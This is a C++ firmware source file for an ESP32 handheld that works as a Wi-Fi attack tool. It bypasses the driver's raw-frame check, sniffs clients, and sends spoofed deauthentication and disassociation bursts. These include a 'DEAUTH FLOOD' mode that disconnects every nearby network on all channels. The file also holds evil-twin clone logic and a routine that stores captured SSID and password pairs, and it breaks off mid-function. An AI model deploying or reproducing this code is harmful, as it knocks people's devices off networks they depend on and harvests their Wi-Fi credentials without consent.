#include "wifi_tests.h"

#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <esp_mac.h>
#include <esp_netif.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <esp_wps.h>
#include "config.h"
#include "ui.h"

// esp_wifi refuses to transmit hand-built 802.11 frames unless this symbol
// reports that the frame passed a sanity check. Bruce and Marauder both
// override it; it lives in the WiFi library, so we provide the same stub.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2,
                                                int32_t arg3) {
  (void)arg;
  (void)arg2;
  (void)arg3;
  return 0;
}

// A clone writes the target BSSID onto the AP interface. Restore the factory
// softAP MAC before the next portal/control AP reuses the radio.
static void restoreFactoryApMac() {
  uint8_t cur[6] = {0}, factory[6] = {0};
  if (esp_read_mac(factory, ESP_MAC_WIFI_SOFTAP) != ESP_OK) return;
  if (esp_wifi_get_mac(WIFI_IF_AP, cur) != ESP_OK) return;
  if (memcmp(cur, factory, 6) == 0) return;
  WiFi.mode(WIFI_AP);
  delay(20);
  esp_wifi_stop();
  delay(40);
  esp_wifi_set_mac(WIFI_IF_AP, factory);
  esp_wifi_start();
  delay(40);
}

// Restore global WiFi flags to sane defaults before leaving a tool.
static void restoreWifiDefaults() {
  WiFi.setAutoReconnect(true);
  WiFi.setSleep(false);
}

namespace {

struct Net {
  String ssid;
  uint8_t bssid[6];
  uint8_t ch;
  int rssi;
  bool open;
  bool hidden;
};

void clip(char *s, size_t maxChars) {
  size_t len = strlen(s);
  if (len <= maxChars) return;
  if (maxChars < 4) {
    s[0] = 0;
    return;
  }
  s[maxChars - 3] = '.';
  s[maxChars - 2] = '.';
  s[maxChars - 1] = 0;
}

// Longest UTF-8 prefix that fits in maxBytes without splitting a glyph.
size_t utf8Trim(const char *s, size_t maxBytes) {
  size_t len = strlen(s);
  if (len <= maxBytes) return len;
  len = maxBytes;
  while (len > 0 && ((uint8_t)s[len] & 0xC0) == 0x80) len--;
  return len;
}

String htmlEscape(const String &in) {
  String out = in;
  out.replace("&", "&amp;");
  out.replace("<", "&lt;");
  out.replace(">", "&gt;");
  out.replace("\"", "&quot;");
  return out;
}

String jsonEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '"' || c == '\\') {
      out += '\\';
      out += c;
    } else if (c == '\n') {
      out += "\\n";
    } else if (c == '\r') {
      out += "\\r";
    } else if ((uint8_t)c < 0x20) {
      char b[7];
      snprintf(b, sizeof(b), "\\u%04x", (uint8_t)c);
      out += b;
    } else {
      out += c;
    }
  }
  return out;
}

void saveCred(const String &ssid, const String &pass) {
  Preferences p;
  if (!p.begin("cydsavedLogins", false)) return;
  String log = p.getString("log", "");
  log += ssid;
  log += " | ";
  log += pass;
  log += "\n";
  if (log.length() > 3500) {
    int cut = log.indexOf('\n', log.length() - 3000);
    log = cut >= 0 ? log.substring(cut + 1) : log.substring(log.length() - 3000);
  }
  p.putString("log", log);
  p.end();
}

int scanNets(Net *nets, int maxN, UI *ui = nullptr) {
  WiFi.persistent(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(120);
  WiFi.scanDelete();
  int r = WiFi.scanNetworks(true, true);
  uint32_t t0 = millis();
  while (r == WIFI_SCAN_RUNNING) {
    if (ui && ui->exitRequested()) {
      WiFi.scanDelete();
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      ui->waitRelease(400);
      return -1;
    }
    int c = WiFi.scanComplete();
    if (c != WIFI_SCAN_RUNNING) { r = c; break; }
    if (millis() - t0 > 12000) { r = WIFI_SCAN_FAILED; break; }
    delay(20);
  }
  int found = r;
  if (found < 0) {
    WiFi.scanDelete();
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return 0;
  }

  int n = 0;
  for (int i = 0; i < found && n < maxN; i++) {
    if (ui && ui->exitRequested()) {
      WiFi.scanDelete();
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      ui->waitRelease(400);
      return -1;
    }
    String ssid = WiFi.SSID(i);
    nets[n].hidden = (ssid.length() == 0);
    nets[n].ssid = nets[n].hidden ? "(hidden)" : ssid;
    const uint8_t *b = WiFi.BSSID(i);
    if (b) {
      memcpy(nets[n].bssid, b, 6);
    } else {
      memset(nets[n].bssid, 0, 6);
    }
    nets[n].ch = (uint8_t)WiFi.channel(i);
    nets[n].rssi = WiFi.RSSI(i);
    nets[n].open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
    n++;
  }
  WiFi.scanDelete();

  for (int i = 0; i < n; i++) {
    for (int j = i + 1; j < n; j++) {
      if (nets[j].rssi > nets[i].rssi) {
        Net tmp = nets[i];
        nets[i] = nets[j];
        nets[j] = tmp;
      }
    }
  }
  return n;
}

int selectNetwork(UI &ui, Net *nets, int n, const char *title) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();
  const int top = HEADER_H + 4;
  const int rowH = 32;
  int visible = (H - top - FOOTER_H) / rowH;
  if (visible < 1) visible = 1;
  int first = 0;

  for (;;) {
    t.fillScreen(C_BG);
    ui.header(title, true);

    for (int i = 0; i < visible && first + i < n; i++) {
      int idx = first + i;
      int y = top + i * rowH;
      uint16_t bg = (i & 1) ? C_PANEL : C_BG;
      t.fillRect(0, y, W, rowH - 1, bg);

      char ssid[40];
      snprintf(ssid, sizeof(ssid), "%s%s", nets[idx].ssid.c_str(),
               nets[idx].open ? "" : " *");
      char fitted[40];
      ui.textFit(ssid, fitted, sizeof(fitted), W - 124, 2);
      snprintf(ssid, sizeof(ssid), "%s", fitted);

      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_TEXT, bg);
      t.drawString(ssid, 10, y + 3, 2);

      char right[24];
      snprintf(right, sizeof(right), "2.4G ch%u %d", nets[idx].ch, nets[idx].rssi);
      t.setTextDatum(TR_DATUM);
      t.setTextColor(nets[idx].rssi > -65 ? C_GOOD : C_MUTED, bg);
      t.drawString(right, W - 10, y + 3, 2);
    }

    if (first > 0) {
      t.fillTriangle(W - 27, top + 10, W - 11, top + 10, W - 19, top, C_AMBER);
    }
    if (first + visible < n) {
      int y = top + visible * rowH - 12;
      t.fillTriangle(W - 27, y, W - 11, y, W - 19, y + 10, C_AMBER);
    }

    ui.footer("2.4G ONLY   < / BOOT = BACK   TAP = TARGET");

    int x, y;
    bool got = ui.waitTap(x, y, true);
    if (!got) return -1;
    if (x < 48 && y < HEADER_H) return -1;

    if (x > W - 40 && (first > 0 || first + visible < n)) {
      if (y < H / 2) {
        if (first > 0) first--;
      } else {
        if (first + visible < n) first++;
      }
      continue;
    }

    if (y >= top && y < top + visible * rowH) {
      int idx = first + (y - top) / rowH;
      if (idx < n) return idx;
    }
  }
}

void drawTestFrame(UI &ui, const char *title, const String &ssid, int ch) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  t.fillScreen(C_BG);
  ui.header(title, true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("TARGET", 12, 42, 1);
  t.setTextColor(C_TEXT, C_BG);
  char buf[40];
  ui.textFit(ssid.c_str(), buf, sizeof(buf), W - 24, 2);
  t.drawString(buf, 12, 56, 2);
  t.setTextColor(C_MUTED, C_BG);
  snprintf(buf, sizeof(buf), "channel %d", ch);
  t.drawString(buf, 12, 78, 1);
}

// ---------------------------------------------------------------------------
// Client tracking + raw deauth engine
// ---------------------------------------------------------------------------
// A deauth is only honoured when it is addressed to a client that the AP
// actually knows about. The old code broadcast one frame with a locally
// administered source and no client address, so every phone ignored it.
// Sniff data/assoc frames, remember (client, AP, channel), then unicast real
// deauth + disassoc frames with the AP's own BSSID as the source.
portMUX_TYPE gSniffMux = portMUX_INITIALIZER_UNLOCKED;

struct ClientInfo {
  uint8_t mac[6];
  uint8_t ap[6];
  uint8_t ch;
  uint32_t seen;
  uint32_t first;
};

ClientInfo gClients[80];
volatile int gClientCount = 0;
volatile uint16_t gEapol = 0;
volatile uint32_t gTxOk = 0;
volatile uint32_t gTxFail = 0;
uint8_t gSniffAp[6];
uint8_t gJoinedMac[8][6];
volatile int gJoinedCount = 0;
uint8_t gCloneMac[6];
uint8_t gOwnApMac[6];   // our own AP BSSID: never learn/kick it as a target
volatile bool gAssocPending = false;
// Short per-MAC guard set by assoc/auth frames seen in the ISR. A phone that
// is mid-handshake toward the clone must not be kicked even before the
// softAP station list catches up (an exact-BSSID clone shares the target MAC,
// so its assoc frames look identical to the real AP's).
#define JOIN_GUARD_MAX 6
uint8_t gGuardMac[JOIN_GUARD_MAX][6];
volatile uint32_t gGuardUntil[JOIN_GUARD_MAX];
volatile int gGuardCount = 0;

static inline IRAM_ATTR void noteJoinGuard(const uint8_t *mac, uint32_t now,
                                           uint32_t holdMs = 8000) {
  if (mac[0] & 0x01) return;
  portENTER_CRITICAL_ISR(&gSniffMux);
  int slot = -1, oldest = 0;
  for (int i = 0; i < (int)gGuardCount; i++) {
    if (memcmp(gGuardMac[i], mac, 6) == 0) { slot = i; break; }
    if ((int32_t)(gGuardUntil[i] - gGuardUntil[oldest]) < 0) oldest = i;
  }
  if (slot < 0) {
    if (gGuardCount < JOIN_GUARD_MAX) slot = gGuardCount++;
    else slot = oldest;
  }
  memcpy(gGuardMac[slot], mac, 6);
  gGuardUntil[slot] = now + holdMs;
  portEXIT_CRITICAL_ISR(&gSniffMux);
}

static bool isGuardProtected(const uint8_t *mac) {
  uint32_t now = millis();
  bool hit = false;
  portENTER_CRITICAL(&gSniffMux);
  for (int i = 0; i < (int)gGuardCount; i++) {
    if ((int32_t)(gGuardUntil[i] - now) > 0 &&
        memcmp(gGuardMac[i], mac, 6) == 0) { hit = true; break; }
  }
  portEXIT_CRITICAL(&gSniffMux);
  return hit;
}

static void cacheJoined(const wifi_sta_list_t &st) {
  int n = st.num;
  if (n > 8) n = 8;
  for (int i = 0; i < n; i++) memcpy(gJoinedMac[i], st.sta[i].mac, 6);
  gJoinedCount = n;
}

static bool isJoined(const uint8_t *mac) {
  for (int i = 0; i < gJoinedCount; i++)
    if (memcmp(gJoinedMac[i], mac, 6) == 0) return true;
  return false;
}
struct ApEntry {
  uint8_t bssid[6];
  uint8_t ch;
};
#define MAX_APS 40
ApEntry gAps[MAX_APS];
volatile int gApCount = 0;
portMUX_TYPE gApMux = portMUX_INITIALIZER_UNLOCKED;

static inline IRAM_ATTR void learnAp(const uint8_t *bssid, uint8_t ch) {
  if (bssid[0] & 0x01) return;
  portENTER_CRITICAL(&gApMux);
  for (int i = 0; i < gApCount; i++) {
    if (memcmp(gAps[i].bssid, bssid, 6) == 0) {
      gAps[i].ch = ch;
      portEXIT_CRITICAL(&gApMux);
      return;
    }
  }
  if (gApCount < MAX_APS) {
    memcpy(gAps[gApCount].bssid, bssid, 6);
    gAps[gApCount].ch = ch;
    gApCount++;
  }
  portEXIT_CRITICAL(&gApMux);
}

volatile bool gSniffFilter = false;
volatile bool gLearnProbes = true;
volatile uint8_t gSniffCh = 6;

void IRAM_ATTR clientSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;

  uint8_t fc = f[0];
  uint8_t typ = (fc >> 2) & 3;
  const uint8_t *a1 = f + 4;
  const uint8_t *a2 = f + 10;
  const uint8_t *a3 = f + 16;
  const uint8_t *ap = nullptr;
  const uint8_t *cl = nullptr;

  // ToDS/FromDS live in FC byte 1, not byte 0. Only distinguish a clone from
  // the real AP when their BSSIDs differ: in an exact-BSSID clone, assoc/auth/
  // EAPOL on the target BSSID is indistinguishable from the real AP's traffic.
  const bool cloneDistinct =
      gSniffFilter && memcmp(gCloneMac, gSniffAp, 6) != 0;

  if (typ == 2) {
    uint8_t ds = f[1] & 0x03;
    if (ds == 1) { ap = a1; cl = a2; }            // to DS: a1=BSSID, a2=SA
    else if (ds == 2) { ap = a2; cl = a1; }       // from DS: a2=BSSID, a1=DA
    else if (ds == 0) { ap = a3; cl = a2; }       // IBSS: a3=BSSID, a2=SA
    else {
      if (len < 30) return;
      ap = a1; cl = f + 24;                       // WDS: a4=SA
    }
    bool qos = (fc & 0x80) != 0;
    int hdr = 24 + (ds == 3 ? 6 : 0) + (qos ? 2 : 0);
    if (len >= hdr + 8) {
      const uint8_t *q = f + hdr;
      if (q[0] == 0xAA && q[1] == 0xAA && q[2] == 0x03 &&
          q[6] == 0x88 && q[7] == 0x8E) {
        if (gEapol < 60000) gEapol++;
        // EAPOL on our own clone BSSID: guard the client through the 4-way.
        if (gSniffFilter && gCloneMac[0] && memcmp(ap, gCloneMac, 6) == 0) {
          if (cloneDistinct) gAssocPending = true;
          // Exact clone shares the real AP's BSSID: never hold a global quiet
          // window (phones retrying the real AP would renew it forever), but
          // still give this MAC a short join grace.
          noteJoinGuard(cl, millis(), cloneDistinct ? 8000 : 2000);
        }
      }
    }
  } else if (typ == 0) {
    uint8_t st = (fc >> 4) & 0x0F;
    if (gSniffFilter && (st == 0 || st == 2 || st == 11) &&
        memcmp(a1, gCloneMac, 6) == 0) {
      // Assoc/auth aimed at the clone/its shared BSSID: protect this MAC so a
      // deauth mid-auth cannot abort the join. Only a distinct clone BSSID
      // proves the phone is joining us, so only then hold global kicks too.
      if (cloneDistinct) gAssocPending = true;
      noteJoinGuard(a2, millis(), cloneDistinct ? 8000 : 2000);
      if (st == 11) return;
    }
    if (st == 8 || st == 5) {
      if (memcmp(a2, gOwnApMac, 6) != 0) {
        uint8_t bch = pkt->rx_ctrl.channel;
        if (bch < 1 || bch > 13) bch = gSniffCh;
        learnAp(a2, bch);
      }
      return;
    }
    if (st == 4) {                                // probe request: learn nearby clients
      if (!gLearnProbes) return;
      // Probes carry no BSSID; only attach them when filtered to a target AP,
      // never to a stale gSniffAp from an earlier run.
      if (!gSniffFilter) return;
      ap = gSniffAp;                              // assume it belongs to the target
      cl = a2;
    } else if (st == 0 || st == 2) {              // assoc / reassoc request
      ap = a1;
      cl = a2;
    } else {
      return;
    }
  } else {
    return;
  }

  if (cl[0] & 0x01) return;                       // multicast/broadcast client
  if (ap[0] & 0x01) return;
  if (gSniffFilter && memcmp(ap, gSniffAp, 6) != 0) return;

  uint8_t ch = pkt->rx_ctrl.channel;
  if (ch < 1 || ch > 13) ch = gSniffCh;
  portENTER_CRITICAL_ISR(&gSniffMux);
  uint32_t now = millis();
  for (int i = 0; i < gClientCount; i++) {
    if (memcmp(gClients[i].mac, cl, 6) == 0) {
      if (memcmp(gClients[i].ap, ap, 6) != 0) {
        memcpy(gClients[i].ap, ap, 6);
        gClients[i].ch = ch;
      }
      gClients[i].seen = now;
      portEXIT_CRITICAL_ISR(&gSniffMux);
      return;
    }
  }
  int slot = -1;
  if (gClientCount < 80) {
    slot = gClientCount++;
  } else {
    slot = 0;
    for (int i = 1; i < 80; i++)
      if (gClients[i].seen < gClients[slot].seen) slot = i;
  }
  ClientInfo &v = gClients[slot];
  memcpy(v.mac, cl, 6);
  memcpy(v.ap, ap, 6);
  v.ch = ch;
  v.seen = now;
  v.first = now;
  portEXIT_CRITICAL_ISR(&gSniffMux);
}

void setProbeLearning(bool on) { gLearnProbes = on; }

void startClientSniff(bool filter, const uint8_t *ap, uint8_t ch) {
  portENTER_CRITICAL(&gSniffMux);
  gClientCount = 0;
  gJoinedCount = 0;
  gGuardCount = 0;
  for (int i = 0; i < JOIN_GUARD_MAX; i++) gGuardUntil[i] = 0;
  portEXIT_CRITICAL(&gSniffMux);
  gAssocPending = false;
  gSniffFilter = filter;
  if (ap) memcpy(gSniffAp, ap, 6);
  gSniffCh = ch;
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(clientSniffer);
  esp_wifi_set_promiscuous(true);
}

void stopClientSniff() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  memset(gOwnApMac, 0, sizeof(gOwnApMac));
  portENTER_CRITICAL(&gSniffMux);
  gClientCount = 0;
  gGuardCount = 0;
  for (int i = 0; i < JOIN_GUARD_MAX; i++) gGuardUntil[i] = 0;
  portEXIT_CRITICAL(&gSniffMux);
}

int copyClients(ClientInfo *out, int maxN) {
  portENTER_CRITICAL(&gSniffMux);
  uint32_t now = millis();
  int n = 0;
  for (int i = 0; i < gClientCount && n < maxN; i++) {
    if (now - gClients[i].seen > 15000) continue;   // stale: client gone or roamed
    out[n++] = gClients[i];
  }
  portEXIT_CRITICAL(&gSniffMux);
  return n;
}

int currentClientCount() {
  portENTER_CRITICAL(&gSniffMux);
  int n = gClientCount;
  portEXIT_CRITICAL(&gSniffMux);
  return n;
}

// Raw management TX. In APSTA the STA interface can reject frames while the
// softAP owns the radio, so fall back to the AP interface before giving up.
void carrierAp() {
  wifi_mode_t wm = WIFI_MODE_NULL;
  esp_wifi_get_mode(&wm);
  if (wm == WIFI_MODE_AP || wm == WIFI_MODE_APSTA) {
    if (esp_wifi_get_mac(WIFI_IF_AP, gOwnApMac) != ESP_OK)
      memset(gOwnApMac, 0, sizeof(gOwnApMac));
    return;
  }
  WiFi.mode(WIFI_AP);
  WiFi.softAP("_", nullptr, 1, 1, 1);
  delay(60);
  esp_wifi_set_ps(WIFI_PS_NONE);
  if (esp_wifi_get_mac(WIFI_IF_AP, gOwnApMac) != ESP_OK)
    memset(gOwnApMac, 0, sizeof(gOwnApMac));
}

bool rawTx(const uint8_t *f, int len) {
  // Pick the interface that actually owns the radio. In AP/APSTA the STA
  // interface can report success while silently dropping management frames,
  // which looked like "KICKING" on screen but never reached the client.
  wifi_mode_t wm = WIFI_MODE_NULL;
  esp_wifi_get_mode(&wm);
  bool apFirst = (wm == WIFI_MODE_AP || wm == WIFI_MODE_APSTA);

  auto tryTx = [&](wifi_interface_t ifx) -> bool {
    esp_err_t err = esp_wifi_80211_tx(ifx, f, len, true);
    // The driver returns ESP_ERR_NO_MEM when its small static TX pool is
    // full. Bruce retries instead of dropping the frame; do the same.
    for (uint8_t i = 0; err == ESP_ERR_NO_MEM && i < 20; i++) {
      delayMicroseconds(180);
      if ((i & 3) == 3) yield();
      err = esp_wifi_80211_tx(ifx, f, len, true);
    }
    if (err == ESP_OK) gTxOk++; else gTxFail++;
    return err == ESP_OK;
  };

  if (apFirst) {
    if (tryTx(WIFI_IF_AP)) return true;
    return tryTx(WIFI_IF_STA);
  }
  if (tryTx(WIFI_IF_STA)) return true;
  return tryTx(WIFI_IF_AP);
}

// One burst is 3 repeats x 4 frames (deauth+disassoc, both directions).
constexpr uint32_t kDeauthFramesPerBurst = 12;

void sendDeauthBurst(const uint8_t *client, const uint8_t *ap, uint8_t ch,
                     uint16_t &seq) {
  if (ch) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    gSniffCh = ch;
  }

  // Bruce sends four directions per target: AP->STA deauth, AP->STA disassoc,
  // STA->AP deauth, STA->AP disassoc. iOS ignores reason 0x0F and friends;
  // cycle the three codes clients actually honour (class 3, unspecified,
  // auth expired).
  static const uint8_t reasons[3] = {0x07, 0x01, 0x02};
  static uint8_t reasonIdx = 0;
  uint8_t reason = reasons[reasonIdx++ % 3];

  uint8_t ap_to_sta[26] = {0xC0, 0x00};
  memcpy(ap_to_sta + 4, client, 6);
  memcpy(ap_to_sta + 10, ap, 6);
  memcpy(ap_to_sta + 16, ap, 6);

  uint8_t sta_to_ap[26] = {0xC0, 0x00};
  memcpy(sta_to_ap + 4, ap, 6);
  memcpy(sta_to_ap + 10, client, 6);
  memcpy(sta_to_ap + 16, ap, 6);

  auto stamp = [&](uint8_t *fr) {
    uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
    fr[22] = (uint8_t)(sc & 0xFF);
    fr[23] = (uint8_t)(sc >> 8);
    fr[24] = reason;
    fr[25] = 0;
  };

  for (int repeat = 0; repeat < 3; repeat++) {
    stamp(ap_to_sta);
    rawTx(ap_to_sta, sizeof(ap_to_sta));

    uint8_t dis_ap[26];
    memcpy(dis_ap, ap_to_sta, sizeof(dis_ap));
    dis_ap[0] = 0xA0;
    stamp(dis_ap);
    rawTx(dis_ap, sizeof(dis_ap));

    stamp(sta_to_ap);
    rawTx(sta_to_ap, sizeof(sta_to_ap));

    uint8_t dis_sta[26];
    memcpy(dis_sta, sta_to_ap, sizeof(dis_sta));
    dis_sta[0] = 0xA0;
    stamp(dis_sta);
    rawTx(dis_sta, sizeof(dis_sta));
  }
}

uint32_t deauthClients(uint16_t &seq, UI *ui = nullptr,
                        bool *cancelled = nullptr) {
  ClientInfo snap[80];
  int n = copyClients(snap, 80);
  uint32_t sent = 0;
  for (int ch = 1; ch <= 13; ch++) {
    bool tuned = false;
    for (int i = 0; i < n; i++) {
      if (snap[i].ch != ch) continue;
      if (digitalRead(0) == LOW || (ui && ui->exitRequested(true))) {
        if (cancelled) *cancelled = true;
        return sent;
      }
      if (!tuned) {
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        gSniffCh = ch;
        delayMicroseconds(3000);
        tuned = true;
      }
      sendDeauthBurst(snap[i].mac, snap[i].ap, 0, seq);
      sent++;
      if ((sent & 3) == 0) yield();
      if (sent >= 32) return sent;
    }
  }
  return sent;
}

// Unicast deauth to the clients learned for one BSSID. The softAP is already
// parked on the target channel, so nothing is retuned and the guest that is
// joining is never disturbed.
uint32_t kickLearned(uint16_t &seq, const uint8_t *ap, int budget,
                     int *protectedOut = nullptr, UI *ui = nullptr,
                     bool *cancelled = nullptr) {
  if (protectedOut) *protectedOut = 0;
  ClientInfo snap[80];
  int n = copyClients(snap, 80);
  uint32_t sent = 0;
  int protectedCount = 0;
  static int cursor = 0;
  if (n <= 0) { cursor = 0; return 0; }
  if (cursor >= n) cursor = 0;
  size_t base = (size_t)cursor;
  for (size_t k = 0; k < (size_t)n && sent < (uint32_t)budget; k++) {
    if (digitalRead(0) == LOW || (ui && ui->exitRequested(true))) {
      if (cancelled) *cancelled = true;
      if (protectedOut) *protectedOut = protectedCount;
      return sent;
    }
    size_t i = (base + k) % (size_t)n;
    if (ap && memcmp(snap[i].ap, ap, 6) != 0) continue;
    if (isJoined(snap[i].mac) || isGuardProtected(snap[i].mac) ||
        millis() - snap[i].first < 1500) {
      protectedCount++;
      continue;
    }
    sendDeauthBurst(snap[i].mac, snap[i].ap, 0, seq);
    sent++;
    cursor = (int)((i + 1) % (size_t)n);
  }
  if (protectedOut) *protectedOut = protectedCount;
  return sent;
}

// Broadcast sweep over every learned AP, one channel at a time. The radio
// needs a moment to settle after a channel change, so a tight per-channel
// burst beats retuning for every frame.
uint32_t kickSweep(uint16_t &seq, uint32_t &sweeps, UI *ui = nullptr,
                   bool *cancelled = nullptr) {
  ApEntry snap[MAX_APS];
  int n;
  portENTER_CRITICAL(&gApMux);
  n = gApCount;
  memcpy(snap, gAps, sizeof(ApEntry) * n);
  portEXIT_CRITICAL(&gApMux);

  static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  static const uint8_t reason = 0x07;
  uint32_t sent = 0;

  for (uint8_t ch = 1; ch <= 13; ch++) {
    bool tuned = false;
    for (int i = 0; i < n; i++) {
      if (digitalRead(0) == LOW || (ui && ui->exitRequested(true))) {
        if (cancelled) *cancelled = true;
        return sent;
      }
      if (snap[i].ch != ch) continue;
      if (!tuned) {
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        gSniffCh = ch;
        delayMicroseconds(4000);
        tuned = true;
      }
      uint8_t de[26] = {0xC0, 0x00};
      memcpy(de + 4, bcast, 6);
      memcpy(de + 10, snap[i].bssid, 6);
      memcpy(de + 16, snap[i].bssid, 6);
      uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
      de[22] = (uint8_t)(sc & 0xFF);
      de[23] = (uint8_t)(sc >> 8);
      de[24] = reason;
      if (rawTx(de, sizeof(de))) sent++;
      de[0] = 0xA0;
      sc = (uint16_t)((seq++ & 0x0FFF) << 4);
      de[22] = (uint8_t)(sc & 0xFF);
      de[23] = (uint8_t)(sc >> 8);
      if (rawTx(de, sizeof(de))) sent++;
      if ((sent & 15) == 0) yield();
    }
  }
  sweeps++;
  return sent;
}

void deauthAll(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  carrierAp();
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
  gTxOk = 0;
  gTxFail = 0;

  t.fillScreen(C_BG);
  ui.header("DEAUTH FLOOD", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("sniffing clients, hopping 1-13", 12, 44, 1);
  t.drawString("BOOT / TAP = STOP", 12, 58, 1);

  gApCount = 0;
  startClientSniff(false, nullptr, 1);

  uint16_t seq = 0;
  uint32_t frames = 0;
  uint32_t lastAtk = 0;
  uint32_t lastSweep = 0;
  uint32_t sweeps = 0;
  uint32_t lastHop = millis();
  uint8_t hop = 1;
  int peak = 0;

  bool cancelled = false;
  ui.waitRelease(60);  // drop any stale touch latch before arming STOP
  while (digitalRead(0) == HIGH && !cancelled) {
    // Any touch on the status screen stops the flood; the header X also
    // works, and BOOT exits. Keeping only the header meant the footer's
    // "TAP = STOP" did nothing.
    if (ui.exitRequested(true)) { cancelled = true; break; }
    if (ui.touch().pressed()) {
      ui.waitRelease(250);
      break;
    }

    if (millis() - lastHop > 150) {
      lastHop = millis();
      hop = (hop >= 13) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
      gSniffCh = hop;
    }

    // Throttle the all-channel sweep so the sniffer gets real dwell time on
    // the hop channel between passes instead of being retuned every 12 ms.
    if (millis() - lastSweep > 90) {
      lastSweep = millis();
      frames += kickSweep(seq, sweeps, &ui, &cancelled);
      if (cancelled) break;
      gSniffCh = hop;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (millis() - lastAtk > 240) {
      lastAtk = millis();
      frames += deauthClients(seq, &ui, &cancelled) * kDeauthFramesPerBurst;
      if (cancelled) break;
      int n = currentClientCount();
      if (n > peak) peak = n;

      // The attack sweep retunes the radio; park it back on the sniff hop.
      gSniffCh = hop;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);

      t.fillRect(0, 78, W, 96, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_GREEN, C_BG);
      char buf[40];
      snprintf(buf, sizeof(buf), "clients: %d", n);
      t.drawString(buf, 12, 82, 2);
      t.setTextColor(C_AMBER, C_BG);
      snprintf(buf, sizeof(buf), "kicks: %lu", (unsigned long)frames);
      t.drawString(buf, 12, 108, 2);
      t.setTextColor(C_MUTED, C_BG);
      snprintf(buf, sizeof(buf), "ch %d  aps %d  peak %d", hop,
               (int)gApCount, peak);
      t.drawString(buf, 12, 136, 1);
      t.setTextColor(gTxFail > gTxOk ? C_AMBER : C_GREEN, C_BG);
      snprintf(buf, sizeof(buf), "tx %lu ok  %lu fail", (unsigned long)gTxOk,
               (unsigned long)gTxFail);
      t.drawString(buf, 12, 152, 1);
      if (n == 0) {
        t.setTextColor(C_AMBER, C_BG);
        t.drawString("listening for traffic...", 12, 166, 1);
      }
    }
    delay(4);
  }

  stopClientSniff();
  ui.waitRelease(400);
  while (digitalRead(0) == LOW) delay(10);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);

  t.fillScreen(C_BG);
  ui.header("DEAUTH FLOOD", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_AMBER, C_BG);
  char done[48];
  snprintf(done, sizeof(done), "%lu kicks, %d clients", (unsigned long)frames, peak);
  t.drawString(done, 12, 70, 2);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("tap to return", 12, 104, 1);
  ui.footer("TAP = BACK");
  int x, y;
  ui.waitTap(x, y, true);
  ui.waitRelease(400);
}

}  // namespace

namespace wifi_tests {

void wifiSetProbeLearning(bool on) { setProbeLearning(on); }
bool sniffGuardProtected(const uint8_t *mac) { return isGuardProtected(mac); }

void openConnect(UI &ui) {
  Net nets[24];
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  t.fillScreen(C_BG);
  ui.header("OPEN WIFI", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("Scanning for open networks...", 12, 48, 2);

  int total = scanNets(nets, 24, &ui);
  if (total < 0) return;
  Net open[24];
  int m = 0;
  for (int i = 0; i < total; i++) {
    if (nets[i].open && !nets[i].hidden) open[m++] = nets[i];
  }

  if (m == 0) {
    t.fillScreen(C_BG);
    ui.header("OPEN WIFI", true);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("No open networks in range.", 12, 60, 2);
    ui.footer("BOOT = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  int sel = selectNetwork(ui, open, m, "OPEN WIFI");
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  String ssid = open[sel].ssid;
  uint8_t ch = open[sel].ch;
  uint8_t bssid[6];
  memcpy(bssid, open[sel].bssid, 6);

  t.fillScreen(C_BG);
  ui.header("OPEN WIFI", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_AMBER, C_BG);
  t.drawString("fast connecting...", 12, 52, 2);
  t.setTextColor(C_TEXT, C_BG);
